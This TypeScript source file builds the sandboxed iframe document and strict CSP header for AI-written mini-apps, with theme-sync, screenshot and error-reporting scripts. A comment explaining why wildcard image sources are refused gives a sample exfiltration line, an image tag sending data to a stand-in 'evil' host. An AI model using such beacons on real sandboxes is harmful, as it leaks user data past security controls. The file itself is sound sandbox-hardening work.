/**
 * The mini-app sandbox FRAME document — the HTML a sandboxed iframe navigates
 * to (GET /api/apps/[id]/frame or /s/[token]/frame). Pure string building, no
 * DOM: the SERVER renders this, which is the point of the design. The old
 * client-built `srcdoc` approach assigned the document to an iframe already in
 * the DOM, and that assignment could race the element's initial about:blank
 * navigation and be silently dropped (the "Loading… forever" bug). A `src`
 * navigation to this route cannot be lost, the CSP rides a response header
 * instead of a <meta> tag, and the document is curl-able and cacheable.
 *
 * The iframe stays `sandbox="allow-scripts"` (opaque origin): the app gets no
 * cookies, no storage, no parent DOM. Its only egress is the postMessage
 * bridge to the parent AppSandbox, which brokers tool + sqlite calls
 * server-side.
 */

import type { AppViewer } from '@mantle/client-types/app-viewer';

/** The strict sandbox CSP, served as a Content-Security-Policy HEADER on the
 *  frame response. The app may only render — NO network of its own.
 *  `connect-src 'none'` blocks fetch/XHR/WebSocket, and img/font loads are
 *  network too, so they're held to inline sources (data:/blob:) plus the HOST
 *  ORIGIN only — a wildcard would be an exfil channel
 *  (`<img src="https://evil/?d=…">`) despite connect-src 'none'. Same-origin
 *  images are deliberately allowed (Mantle is single-tenant; a request to our
 *  own server leaks nothing) so apps can show brain images and share
 *  attachments. The document's origin is OPAQUE (sandboxed), so CSP `'self'`
 *  is unreliable here — every source names the host origin explicitly:
 *  scripts only from `/app-runtime/` (the shared React/kit/host runtime the
 *  import map points at) and the exact `/canvas-runtime/` files that same map
 *  names (`libraryScripts`, appLibraryScripts), styles/fonts only from
 *  `/share-runtime/` (the self-contained stylesheet the frame links) and
 *  `/fonts/` (owner font library). */
export function buildAppFrameCsp(origin: string, libraryScripts: readonly string[] = []): string {
  const libraries = appLibraryScripts(Object.fromEntries(libraryScripts.map((u, i) => [i, u])))
    .map((u) => ` ${origin}${u}`)
    .join('');
  return (
    // `sandbox allow-scripts` is the load-bearing directive: it sandboxes the
    // DOCUMENT itself (opaque origin, no cookies/storage), not just the iframe
    // that embeds it. Without it, opening the frame URL directly in a tab —
    // it IS a real URL now — would run AI-written app code on the true server
    // origin. With it, the frame is opaque-origin no matter how it's reached;
    // inside the AppSandbox iframe it composes with the identical attribute.
    `sandbox allow-scripts; ` +
    `default-src 'none'; style-src 'unsafe-inline' ${origin}/share-runtime/; ` +
    // share-runtime scripts joined app-runtime for the Drift backdrop
    // (share-page.js + its lazy WebGL chunk) — same-origin built assets,
    // no new capability. The vendored libraries an app may import (echarts,
    // d3, three, konva, paper, katex, the diagram templates; app-build
    // app-libraries.ts) join by exact file, as the app import map names
    // them: the same content-hashed files a Present canvas loads, and not the
    // rest of /canvas-runtime/ (Alpine.js, reveal.js and the vanilla motion
    // build stay out of apps). No 'unsafe-eval', and connect-src stays
    // 'none', so a library adds no way out.
    // 'wasm-unsafe-eval' lets an app compile WebAssembly (the sandbox kit
    // builds Rust to wasm32 for apps) and nothing else: eval and
    // new Function stay blocked, and a wasm module has no I/O of its own,
    // only the imports the app's own script hands it.
    `script-src 'unsafe-inline' 'wasm-unsafe-eval' ${origin}/app-runtime/ ${origin}/share-runtime/${libraries}; ` +
    `img-src data: blob: ${origin}; ` +
    `font-src data: ${origin}/share-runtime/ ${origin}/fonts/; ` +
    "connect-src 'none'; base-uri 'none'; form-action 'none'"
  );
}

/** The vendored library files an app import map names: its values under
 *  /canvas-runtime/, each a plain path (a hashed file name, no query, no space
 *  or `;` that could add a CSP source), sorted and once each. */
export function appLibraryScripts(imports: Record<string, string>): string[] {
  const out = new Set<string>();
  for (const url of Object.values(imports)) {
    if (/^\/canvas-runtime\/[\w.-]+\.js$/.test(url)) out.add(url);
  }
  return [...out].sort();
}

// Host-injected live-theme sync. Lives in the iframe but is NOT part of the
// app bundle, so it works on every app with no rebuild. It applies
// parent-posted {kind:'theme'} updates so a live theme switch restyles a
// running app without a reload. Pure DOM, defensive.
const THEME_SYNC = `
(function(){
  window.addEventListener('message', function(e){
    if(e.source!==window.parent) return;
    var m=e.data; if(!m||m.v!==1) return;
    if(m.kind==='theme'){ var h=document.documentElement; h.className=m.cls||''; if(m.colorTheme){ h.setAttribute('data-color-theme', m.colorTheme); } else { h.removeAttribute('data-color-theme'); } return; }
  });
})();
`;

// Host-injected too, for ui_look (docs/agent-ui.md, "Look"): on `look` from
// the parent, the frame loads its drawer (/share-runtime/frame-look.js, never
// part of an app bundle, so every app answers with no rebuild) and posts one
// `look.res` back: its visible viewport as a PNG data URL, or why not.
export const LOOK_LISTENER = `
(function(){
  window.addEventListener('message', function(e){
    if(e.source!==window.parent) return;
    var m=e.data; if(!m||m.v!==1||m.kind!=='look'||typeof m.id!=='string') return;
    function reply(r){ r.v=1; r.kind='look.res'; r.id=m.id; try{ window.parent.postMessage(r,'*'); }catch(_){} }
    import('/share-runtime/frame-look.js')
      .then(function(x){ return x.drawFrame(typeof m.scale==='number'?m.scale:1); })
      .then(function(url){ reply({ok:true,dataUrl:url}); },
            function(err){ reply({ok:false,error:String((err&&err.message)||err)}); });
  });
})();
`;

/** HTML-attribute escape for the theme values baked into the <html> tag —
 *  they arrive as query params, so they are untrusted for MARKUP purposes
 *  even though a wrong theme is harmless. */
function attr(v: string): string {
  return v.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;');
}

/**
 * Error reporter, installed BEFORE the app module so it can see the app fail
 * during boot.
 *
 * A module-level failure — a link error like `does not provide an export named
 * 'default'`, or a throw at module scope — happens before any component
 * renders, so the kit's ErrorBoundary cannot exist yet, let alone catch it.
 * Nothing was reported, the app never posted `ready`, and the parent could only
 * sit out its 10s watchdog, retry once, and show a causeless "couldn't load the
 * app" some twenty seconds later — the same blank wall for a typo, a dead
 * chunk, or a real crash. Now the parent has the actual reason in milliseconds.
 *
 * `error` on window catches both cases: module link/parse errors surface there
 * even though no user code ran. Capture phase, because a module script's error
 * event does not bubble.
 *
 * It deliberately does NOT try to decide whether the app had already booted —
 * `ready` goes to the (cross-origin) parent, so this document never sees it,
 * and `window.parent.postMessage` cannot be wrapped to eavesdrop. The PARENT
 * already tracks that (`everReadyRef` in app-sandbox) and is the right place to
 * classify: pre-ready error = load failure, post-ready = runtime hiccup. So
 * this reports faithfully and lets the parent judge.
 */
const ERROR_REPORTER = `(function(){
  var last = '';
  function report(msg){
    var text = String(msg || 'the app failed to start');
    if (text === last) return;   // a repeating error must not become a message loop
    last = text;
    try { window.parent.postMessage({ v:1, kind:'error', message: text }, '*'); } catch (_) {}
  }
  window.addEventListener('error', function(e){
    // Subresource load failures (img/link) target an element, not window, and
    // are not app failures — ignore them.
    if (e && e.target && e.target !== window && e.target.tagName) return;
    report((e && (e.message || (e.error && e.error.message))) || 'the app failed to start');
  }, true);
  window.addEventListener('unhandledrejection', function(e){
    report((e && e.reason && (e.reason.message || e.reason)) || 'the app failed to start');
  });
})();`;

/**
 * host.me() (app identity): who runs the app, resolved by the frame route
 * from its verified ticket and baked in BEFORE the app module, where the
 * `@host` kit reads it. Read-only so the app cannot overwrite it by
 * accident; the app could still lie to itself, which is why it is for
 * display only and the SQL `:host_me_*` values are filled by the broker.
 * JSON in a script: `<` and the two JS line separators are escaped, so a
 * display name cannot close the tag.
 */
export function viewerScript(viewer: AppViewer | null | undefined): string {
  if (!viewer) return '';
  const safe = {
    id: typeof viewer.id === 'string' ? viewer.id : null,
    name: typeof viewer.name === 'string' ? viewer.name : null,
    kind: viewer.kind,
  };
  const json = JSON.stringify(safe)
    .replace(/</g, '\\u003c')
    .replace(/\u2028/g, '\\u2028')
    .replace(/\u2029/g, '\\u2029');
  return `<script>Object.defineProperty(window,'__mantleHostMe',{value:Object.freeze(${json})});</script>\n`;
}

export function buildAppFrameHtml(opts: {
  /** The app's built module bundle (esbuild output; esbuild escapes any
   *  `</script` inside string literals, so inlining it is safe). */
  bundleCode: string;
  /** Per-app compiled Tailwind utilities ('' when the build predates CSS). */
  appCss: string;
  /** The shared-runtime import map JSON (specifier → hashed /app-runtime URL). */
  importMapJson: string;
  /** Theme parity, baked at mint time: the host page's <html> class and
   *  data-color-theme. Live changes arrive via the postMessage theme sync. */
  cls: string;
  colorTheme: string | null;
  /** Viewport frame (iframe IS the viewport) vs card frame (auto-sized). */
  viewport: boolean;
  /** The brain's saved background spec (Drift; canonical encoding), or
   *  null/absent for the plain themed ground. Resolved server-side by the
   *  frame route — owner frames from the prefs alone, shared frames gated by
   *  the shareNeat switch. */
  neatSpec?: string | null;
  /** Who runs the app (host.me()); null/absent bakes nothing and host.me()
   *  rejects. Never email: the type has no such field. */
  viewer?: AppViewer | null;
}): string {
  const colorThemeAttr = opts.colorTheme ? ` data-color-theme="${attr(opts.colorTheme)}"` : '';
  return `<!doctype html>
<html class="${attr(opts.cls)}"${colorThemeAttr}>
<head>
<meta charset="utf-8" />
<script type="importmap">${opts.importMapJson}</script>
<link rel="stylesheet" href="/share-runtime/styles.css" />
<link rel="stylesheet" href="/share-runtime/katex/katex.min.css" />
<style>${
    /* Per-app compiled utilities — classes the app's own source uses that
   the shared sheet never scanned. After the shared styles so its @layer order
   is already established. The `</` guard keeps CSS content (arbitrary values
   can hold strings) from closing the tag; the app already runs its own JS in
   this iframe, so this is markup hygiene, not a security boundary. */
    opts.appCss.replace(/<\//g, '<\\/')
  }</style>
<style>/* Paint the iframe canvas with the theme background, NOT transparent: a
   sandboxed (opaque-origin) iframe renders WHITE where it's transparent, so any
   gap between the app content and the iframe height showed a white strip. With
   the themed background, any such gap is invisible (matches the app + host).
   The ground lives on BODY with html left transparent — the /s reader's exact
   arrangement, and load-bearing for the Neat backdrop: a body background on a
   transparent html PROPAGATES to the canvas, painted beneath everything
   including the backdrop's z-index:-1 host, while a background on html (or a
   non-propagating body background) paints in the normal layers, above the
   backdrop, and hides it. */
html,body{margin:0}body{background:var(--background)}#root{padding:0}
/* Scrollbars: no rules here. The linked /share-runtime/styles.css carries
   share-ui's global needle default, the same bar as the host. This block used
   to set scrollbar-width on every element, which in Chromium switches the
   ::-webkit-scrollbar rules off and drew the platform's 11px grey bar. */
${
  opts.viewport
    ? `/* Viewport frame: the iframe IS the viewport, so viewport-height utilities
   are real and the app owns its own layout + scrolling. Full-height plumbing
   so h-full works from the root down. */
html,body,#root{height:100%}
body{overflow:auto}`
    : `/* Card frame: the app is embedded in an auto-sized iframe with no real
   viewport, so viewport-height utilities would inflate it into a tall,
   mostly-empty box (a small app leaves a big blank area below). Collapse them
   to content height — the iframe then hugs the actual content. Belt-and-braces
   with the authoring rule that tells Appsmith not to use these. */
.min-h-screen,.min-h-dvh,.min-h-svh,.min-h-lvh{min-height:0!important}
.h-screen,.h-dvh,.h-svh,.h-lvh{height:auto!important}`
}</style>
${
  /* Translucent card surfaces — ONLY when a Neat ground is painted below
     (no spec ⇒ no override, existing apps stay pixel-identical). 70% is the
     workspace ListCard's idle alpha, so app cards and host cards read as one
     system. Token-level on purpose: apps consume the card colour through
     var(--card) (Tailwind bg-card), so one override restyles them all with no
     per-app opt-in. The derived token lives on html and the override on body
     because a custom property may not reference itself on the same element —
     html still sees the theme's solid --card, body swaps in the mix, and a
     live theme flip recomputes both. --popover stays solid: floating layers
     need an opaque ground, same as the host app. */
  opts.neatSpec
    ? `<style>:root{--card-on-neat:color-mix(in oklab,var(--card) 70%,transparent)}body{--card:var(--card-on-neat)}</style>
`
    : ''
}
</head>
<body class="text-foreground">
${
  /* The brain's saved Drift background, rendered INSIDE the frame document —
     the iframe is opaque-origin (sandbox without allow-same-origin), so
     transparency renders WHITE and the host page's backdrop can never show
     through; the only way the background "transfers" into an app is to
     paint it here. Same host-div + share-page.js contract as the /s reader
     (no mode toggle mounts — that requires the reader's
     data-share-mode-default, which frames deliberately lack), and the
     runtime's class observer repaints it when the parent posts a theme
     change. z-index:-1 sits above the html ground (the canvas layer) and
     below all app content. No data-drift-surface, deliberately: an app's own
     text sits right on the gradient, so every frame, owner or shared, paints
     the floored 'app' look (DriftSurface in drift/spec.ts). */
  opts.neatSpec
    ? `<div data-neat-spec="${attr(opts.neatSpec)}" style="position:fixed;inset:0;z-index:-1;pointer-events:none" aria-hidden="true"></div>\n`
    : ''
}<div id="root"></div>
<script>${ERROR_REPORTER}</script>
${viewerScript(opts.viewer)}<script type="module">${opts.bundleCode}</script>
<script>${THEME_SYNC}</script>
<script>${LOOK_LISTENER}</script>
${opts.neatSpec ? `<script type="module" src="/share-runtime/share-page.js"></script>\n` : ''}</body>
</html>`;
}
